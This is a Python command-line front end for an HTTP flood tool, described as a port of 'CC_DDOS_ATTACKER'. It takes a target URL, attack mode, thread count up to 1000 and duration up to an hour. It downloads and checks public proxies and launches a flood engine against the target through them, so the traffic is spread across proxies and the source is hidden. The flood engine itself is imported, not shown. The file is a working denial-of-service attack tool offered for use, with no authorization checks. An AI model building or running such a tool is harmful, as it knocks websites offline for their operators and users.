"""CLI entry point — port of CC_DDOS_ATTACKER/Attack_CLI/main.py.

Usage examples
--------------
  python -m stress.cli -url http://target -m cc -v 5 -t 200 -s 60 -f proxy.txt
  python -m stress.cli -down -v 5 -f proxy.txt
  python -m stress.cli -check -v 5 -f proxy.txt
"""

import argparse
import logging
import sys
import time
import threading

log = logging.getLogger(__name__)


# ── help text ──────────────────────────────────────────────────────────────

HELP_TEXT = """\
========  Stress Attacker CLI  ========
  -url      Target URL or IP/host (e.g. http://192.168.1.1 | 192.168.1.1:8080)
  -m        Attack mode: cc | post | head  (default: cc)
  -v        Proxy type: 4 | 5 | http       (default: 5)
  -t        Thread count                    (default: 200, max: 1000)
  -s        Duration in seconds             (default: 60,  max: 3600)
  -f        Proxy file path                 (default: proxy.txt)
  -b        Brute mode 0|1                  (default: 0)
  -data     POST body string (post mode only)
  -cookies  Cookie string, e.g. 'id=x;ua=y'
  -down     Download proxies (then exit)
  -check    Check proxies   (then exit)
  -verbose  Enable debug logging (disabled by default for performance)
  -h/--help Show this message
======================================="""


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(add_help=False)
    p.add_argument("-url",     default="")
    p.add_argument("-m",       default="cc")
    p.add_argument("-v",       default="5")
    p.add_argument("-t",       type=int, default=200)
    p.add_argument("-s",       type=int, default=60)
    p.add_argument("-f",       default="proxy.txt")
    p.add_argument("-b",       type=int, default=0)
    p.add_argument("-data",    default="")
    p.add_argument("-cookies", default="")
    p.add_argument("-down",    action="store_true")
    p.add_argument("-check",   action="store_true")
    p.add_argument("-verbose", action="store_true")
    p.add_argument("-h", "--help", action="store_true")
    return p


def main(argv: list[str] | None = None) -> None:
    parser = build_parser()
    args = parser.parse_args(argv)

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.WARNING,
        format="%(asctime)s %(levelname)-8s %(message)s",
    )

    if args.help:
        print(HELP_TEXT)
        return

    # ── lazy imports so startup is fast for --help ─────────────────────
    from stress.net.proxy import DownloadProxies, check_list, check_socks, save_proxies
    from stress.net.target import resolve_target
    from stress.core.interface import AttackConfig
    from stress.engines.cc_flood import CcFloodEngine

    proxy_ver = args.v  # "4" | "5" | "http"

    # ── download mode ──────────────────────────────────────────────────
    if args.down:
        print(f"> Downloading {proxy_ver} proxies → {args.f}")
        proxies = DownloadProxies(proxy_ver)
        save_proxies(proxies, args.f)
        print(f"> Done. {len(proxies)} proxies saved to {args.f}")
        return

    # ── check mode ─────────────────────────────────────────────────────
    if args.check:
        print(f"> Checking proxies in {args.f} …")
        proxies = check_list(args.f)
        print(f"> {len(proxies)} valid format. Validating connectivity…")

        checked = [0]
        total = len(proxies)

        def _progress(n, t):
            checked[0] = n
            sys.stdout.write(f"\r> Checked {n}/{t}   ")
            sys.stdout.flush()

        valid = check_socks(3, proxy_ver, proxies, on_progress=_progress)
        print(f"\n> {len(valid)} proxies alive → saving to {args.f}")
        save_proxies(valid, args.f)
        return

    # ── attack mode ────────────────────────────────────────────────────
    if not args.url:
        print("> No target URL specified. Use -url http://target")
        print(HELP_TEXT)
        sys.exit(1)

    try:
        rt = resolve_target(
            args.url,
            mode="auto",
            default_port=80,
            default_scheme="http",
            resolve_dns=False,   # CC reaches the target via proxy — keep the hostname
        )
    except ValueError as exc:
        print(f"> Invalid target: {exc}")
        sys.exit(1)
    target, path, port, protocol = rt.host, rt.path, rt.port, rt.scheme

    import os
    if not os.path.exists(args.f):
        print(f"> Proxy file not found: {args.f}")
        print("> Run with -down to download proxies first.")
        sys.exit(1)

    proxies = check_list(args.f)
    if not proxies:
        print("> No valid proxies in file. Download / check proxies first.")
        sys.exit(1)
    print(f"> {len(proxies)} proxies loaded from {args.f}")

    proxy_type_map = {"4": 4, "5": 5, "http": 0}

    try:
        cfg = AttackConfig(
            target_ip=target,
            target_port=port,
            duration=args.s,
            thread_count=args.t,
        )
    except ValueError as exc:
        print(f"> Config error: {exc}")
        sys.exit(1)

    progress_vals: list[int] = []

    def _on_progress(pct: int) -> None:
        progress_vals.append(pct)
        bar = "█" * (pct // 5) + "░" * (20 - pct // 5)
        sys.stdout.write(f"\r> [{bar}] {pct:3d}%  ")
        sys.stdout.flush()

    engine = CcFloodEngine(
        cfg,
        on_progress=_on_progress,
        path=path,
        protocol=protocol,
        mode=args.m,
        proxy_type=proxy_type_map.get(proxy_ver, 5),
        proxies=proxies,
        data=args.data,
        cookies=args.cookies,
        brute=bool(args.b),
    )

    print(
        f"> Flooding {args.url} | mode={args.m} proxy={proxy_ver} "
        f"threads={args.t} duration={args.s}s"
    )
    print("> Press Ctrl+C to stop early.")

    engine.start()

    try:
        while engine.is_running:
            time.sleep(0.2)
    except KeyboardInterrupt:
        engine.stop()

    print(f"\n> Done.")


if __name__ == "__main__":
    main()
